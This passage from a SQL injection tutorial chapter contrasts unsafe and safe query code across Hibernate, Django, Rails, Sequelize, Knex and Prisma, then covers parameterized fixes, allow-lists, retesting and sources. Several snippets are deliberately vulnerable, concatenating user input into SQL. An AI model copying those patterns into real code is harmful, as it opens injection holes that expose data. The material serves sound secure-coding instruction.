Product.find_by_sql(["SELECT * FROM products WHERE name = '%s'", user_input]) # %s in find_by_sql is NOT a bind in older usage patterns — verify per Rails version
```

In Node's Sequelize and Knex, replacements and bindings are safe:

```js
// Sequelize replacements — safe
await sequelize.query("SELECT * FROM products WHERE name = :name",
  { replacements: { name: userInput }, type: QueryTypes.SELECT });

// Sequelize where with attributes — safe
await Product.findAll({ where: { name: userInput } });

// Knex bindings — safe
await knex("products").where("name", userInput);
await knex.raw("SELECT * FROM products WHERE name = ?", [userInput]);
```

and template-literal gluing is not:

```js
await sequelize.query(`SELECT * FROM products WHERE name = '${userInput}'`);
await Product.findAll({ order: [[userInput, "ASC"]] });        // column position, check version behaviour
await Product.findAll({ where: sequelize.literal(`stock > ${minStock}`) });
await knex.raw(`SELECT * FROM products WHERE name = '${userInput}'`);
await knex("products").orderByRaw(userInput);
await knex("products").whereRaw(`name = '${userInput}'`);
```

And in Prisma, the API names themselves draw the line — the tagged template binds values, the `Unsafe` variants cannot:

```ts
// Safe: tagged template parameterizes values automatically
const rows = await prisma.$queryRaw`
  SELECT * FROM products WHERE name = ${userInput}`;

// Safe: $queryRaw with Prisma.sql fragments composed carefully
import { Prisma } from "@prisma/client";
const where = Prisma.sql`WHERE name = ${userInput}`;
```

```ts
// String built first, then passed — Prisma cannot parameterize a finished string
const sql = "SELECT * FROM products WHERE name = '" + userInput + "'";
await prisma.$queryRawUnsafe(sql);

// $executeRawUnsafe with formatting — same issue on the write path
await prisma.$executeRawUnsafe(
  `UPDATE products SET price = ${price} WHERE id = ${id}`);

// Prisma.raw on a fragment containing user input
await prisma.$queryRaw`SELECT * FROM products ORDER BY ${Prisma.raw(sortKey)}`;
```

The review checklist the skill distils from all of this fits on an index card: for every escape-hatch hit, ask one question — *does request data reach the string?*

| Framework | Search terms | Question per hit |
|---|---|---|
| Hibernate/JPA | `createQuery(`, `createNativeQuery`, `String.format`, `+` inside query strings | Does request data reach the string? |
| Django | `extra(`, `RawSQL`, `.raw(`, `cursor.execute` with f-string or `%` | Are params passed as parameters or formatted in? |
| Rails | `where("`, `order(params`, `find_by_sql`, `select(params`, string interpolation in query methods | String form or hash/bind form? |
| Sequelize | `literal(`, `sequelize.query` with template literals, `order:` from request | Are replacements used for every value? |
| Knex | `raw(`, `whereRaw`, `orderByRaw` with template literals | `?`/`??` bindings or interpolation? |
| Prisma | `$queryRawUnsafe`, `$executeRawUnsafe`, `Prisma.raw` | Does request data enter the string? |

Three review lessons deserve emphasis, because each has hidden a real bug behind an apparently safe surface:

- **A parameterized call can still bind the wrong variable** — for example binding a cleaned copy of the input while concatenating the original. Trace the exact variable, not the intention.
- **A stored procedure can be safe outside and dynamic inside.** The call site binds its parameter beautifully, and then the procedure's body glues that parameter into a new sentence and executes it. The web tier looks clean; the bug lives one layer down. Read procedure bodies, or state plainly in the report that they were not available.
- **Stored values detonate later.** A value saved safely today can be glued into a different query tomorrow — in an admin panel, an export, a batch job — often under a more privileged account. This is <mark>second-order</mark> injection, and it is why "the storing request tested clean" is not the end of an audit. The database is not a washing machine: a stored string is still attacker-controlled data.

## Step 9 — The proper fix: separate the sentence from the values

> **The big idea:** Send the sentence's shape first and the values separately, so the grammar is fixed before any visitor text arrives.

Now the repair, and it is worth understanding *why* it works, because the why is what separates a fix from a filter.

```diff
- Not a filter and not a blocklist in front of the glued sentence
+ Separating the sentence from the values, so the grammar is fixed before any visitor text arrives
```

The vulnerable pattern glued the sentence and the values into one text *before* the database saw them, so the database could not tell grammar from data. The proper fix — <mark>parameterized queries</mark>, also called <mark>prepared statements</mark> — reverses the order of events:

1. The program sends the database the sentence's *shape* first, with a placeholder — a `?` or a named marker — where each value will go.
2. The database parses that shape and fixes its grammar. The plan is set; the grammar can no longer change.
3. The program then sends the values separately, and the database inserts them *as data only*, into the already-fixed shape.

A quote inside a value now has no grammatical meaning at all. It is just a character in a string the database is holding, the way a quote inside a spreadsheet cell is just a character. The visitor's text can no longer co-author the sentence, because the sentence was finished before the text arrived.

Here is the fix in the stacks you just saw broken. First, Hibernate, binding the value to its named placeholder instead of gluing it:

```java
Query<Product> q = session.createQuery(
    "from Product p where p.name = :name", Product.class);
q.setParameter("name", userInput);
```

Django, passing the value as a parameter alongside the clause rather than formatting it in — and, better still, using the ORM's ordinary lookup, which binds for you:

```python
# extra() with params is safe; extra() with % formatting is not
Product.objects.extra(where=["name = %s"], params=[user_input])   # safe form
```

```python
Product.objects.filter(name=user_input)
```

Rails, in bind form:

```ruby
Product.where("name = ?", user_input)
Product.where("name = :name", name: user_input)
```

Sequelize and Knex, with replacements and bindings:

```js
// Sequelize replacements — safe
await sequelize.query("SELECT * FROM products WHERE name = :name",
  { replacements: { name: userInput }, type: QueryTypes.SELECT });

// Knex bindings — safe
await knex("products").where("name", userInput);
await knex.raw("SELECT * FROM products WHERE name = ?", [userInput]);
```

And Prisma, using the tagged template that parameterizes automatically:

```ts
// Safe: tagged template parameterizes values automatically
const rows = await prisma.$queryRaw`
  SELECT * FROM products WHERE name = ${userInput}`;
```

Three things parameterization does *not* do — and a proper fix handles each of them separately:

**Identifiers cannot be bound.** A placeholder can stand for a value, never for a table name, a column name, a sort column, or a sort direction: the grammar needs those fixed before values arrive, in every engine. The fix for those slots is an <mark>allow-list</mark> — the program maps the visitor's choice through a fixed server-side list ("if they asked for `name`, use this column; if `price`, that one; anything else, refuse") so the only identifiers that can ever reach the sentence are ones the programmer wrote.

**Patterns need their wildcards escaped.** Inside a `LIKE` search pattern, `%` and `_` are special characters that broaden the search. That is not grammar injection, but it is information leakage when a search crosses permission boundaries. The fix binds the value *and* escapes its wildcards, naming the escape character explicitly:

```sql
WHERE name LIKE ? ESCAPE '\'
```

**Stored procedures must bind inside, too.** The engine's own parameterization mechanism, used correctly, looks like this on SQL Server — the dynamic statement receives its value as a declared parameter rather than as glued text:

```sql
EXEC sp_executesql
  N'SELECT * FROM orders WHERE customer = @c',
  N'@c nvarchar(100)',
  @c = @customer;
```

Around those core fixes, the defence notes add the supporting habits: validate types at the boundary (parse integers as integers and dates as dates before any query runs); give the application's database account only the grants its functions need, with no host file access and no administrative rights; return generic errors to clients while logging the detailed database errors server-side; disable stacked queries at the driver level when the application does not need them; audit ORM escape hatches in review with the same suspicion as handwritten SQL; and treat any web application firewall — a filter sitting in front of the site, blocking suspicious-looking requests — as defence in depth only. A filter buys time. It is not the fix, and the next step shows how you can tell the difference.

## Step 10 — Retest: proving the fix, not just believing it

> **The big idea:** A fix is a claim, and claims get tested — replay the original proof until it produces nothing at all.

A fix is a claim, and claims get tested.

The operator replays the original proof — the quote, the true/false pair, the version comment — and its variants, against the fixed page. After a real parameterization fix, none of them produces any difference at all: true and false behave identically, because the condition is never evaluated; it is just text being searched for.

Then the retest widens, because fixes are famously applied to exactly one parameter:

- Retest the sort column, sort direction, and page-size slots separately — the slots parameterization could not have covered, which should now be allow-listed.
- Retest sibling parameters and sibling endpoints that share the same query builder.
- Retest through the other content types the API accepts — form, JSON, multipart — because parsers differ.
- Check the procedure bodies behind the endpoint, or record that they were not available for review.
- On PHP/MySQL stacks, confirm the connection charset and prepare emulation settings, the historical corner where "prepared" statements were quietly glued client-side instead.
- Confirm error behaviour after the fix is generic to the client and detailed only in server logs.

The skill's verification checklist for a claimed fix is exactly those six items. A retest that only replays the single reported payload, on the single reported parameter, is the most common way a "fixed" bug survives — one parameter over.

Finally, the finding itself is written in the Evidence → Finding → Path shape the skill uses everywhere: the raw requests and responses as evidence; the interpreted result — endpoint, parameter, channel, engine, root cause, proven impact first and plausible impact clearly labelled — as the finding; and the attack path, blast radius, fix path, and retest record as the path. Error text is quoted verbatim, truncated values are reported as prefixes and called prefixes, and inferred facts are labelled inferred. A report that separates what was proven from what is plausible is more credible, and more actionable, than one that merges them.

## The story, retold in one breath

> **The big idea:** Think like the database, measure like a scientist, stop like a professional.

A page glued visitor text into a database sentence. A tester with written permission recorded a baseline, broke the sentence with one quote, proved grammar control with a true/false pair no innocent explanation could produce, and then — through errors when the database complained aloud, through behaviour when it stayed silent, and through the clock when it gave nothing else — asked it the smallest questions that proved the channel: a version, a database name, an account. The same gluing pattern turned up in code review, hiding in ORM escape hatches and procedure bodies. And the fix was not a filter and not a blocklist: it was separating the sentence from the values, so the grammar is fixed before any visitor text arrives — with allow-lists for the slots that can never be bound, least privilege for the account that asks, and a retest that replayed the proof until it produced nothing at all.

That is the whole craft of this chapter: think like the database, measure like a scientist, stop like a professional.

## Sources & further reading

- OWASP — SQL Injection Prevention Cheat Sheet. Parameterization, allow-listing for identifiers, and the defence model used in this chapter. https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
- OWASP — Testing for SQL Injection (WSTG-INPV-05), OWASP Web Security Testing Guide. Detection and confirmation methodology. https://owasp.org/www-project-web-security-testing-guide/
- CWE-89 — Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection'). MITRE. The weakness definition this chapter's findings map to. https://cwe.mitre.org/data/definitions/89.html
- PortSwigger Web Security Academy — SQL injection. Lab-backed treatment of UNION, blind, error-based, and out-of-band techniques. https://portswigger.net/web-security/sql-injection
- PortSwigger Web Security Academy — SQL injection cheat sheet. Per-engine function and comment syntax tables. https://portswigger.net/web-security/sql-injection/cheat-sheet
- sqlmap project — official documentation and wiki. Flag semantics for `--technique`, `--level`, `--risk`, `--tamper`, and `--second-url`. https://sqlmap.org/ and https://github.com/sqlmapproject/sqlmap/wiki/Usage
- MySQL 8.0 Reference Manual — XML functions (`EXTRACTVALUE`, `UPDATEXML`), `LOAD_FILE`, `INTO OUTFILE`, `secure_file_priv`, and information_schema. Oracle. https://dev.mysql.com/doc/refman/8.0/en/
- PostgreSQL Documentation (15/16) — `COPY`, `pg_sleep`, casts and type resolution, `pg_roles`, and the server-file/program roles. https://www.postgresql.org/docs/current/
- Microsoft Learn — SQL Server documentation: `xp_cmdshell`, `sp_configure`, linked servers, `fn_my_permissions`, and data type precedence in UNION. https://learn.microsoft.com/en-us/sql/
- Django Documentation — Database access and raw SQL warnings for `extra()`, `RawSQL`, and `raw()`. https://docs.djangoproject.com/en/stable/topics/db/sql/
- Ruby on Rails Guides — Active Record Query Interface, including the SQL-injection notes on `order`, `where`, and `find_by_sql`. https://guides.rubyonrails.org/active_record_querying.html
- Prisma Documentation — Raw queries, `$queryRaw` vs `$queryRawUnsafe`, and `Prisma.raw`. https://www.prisma.io/docs/orm/prisma-client/queries/raw-sql
- PHP Manual — PDO prepared statements, emulation, and connection charset handling. https://www.php.net/manual/en/pdo.prepared-statements.php

The full reference for everything in this chapter — all five engines in depth, stacked queries, out-of-band design per engine, filter and tamper diagnosis, GraphQL and JSON/XML contexts, and the complete reporting format — is the skill file linked at the top: [Arsenal/web/offensive-sqli/SKILL.md](../../../Arsenal/web/offensive-sqli/SKILL.md).

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*
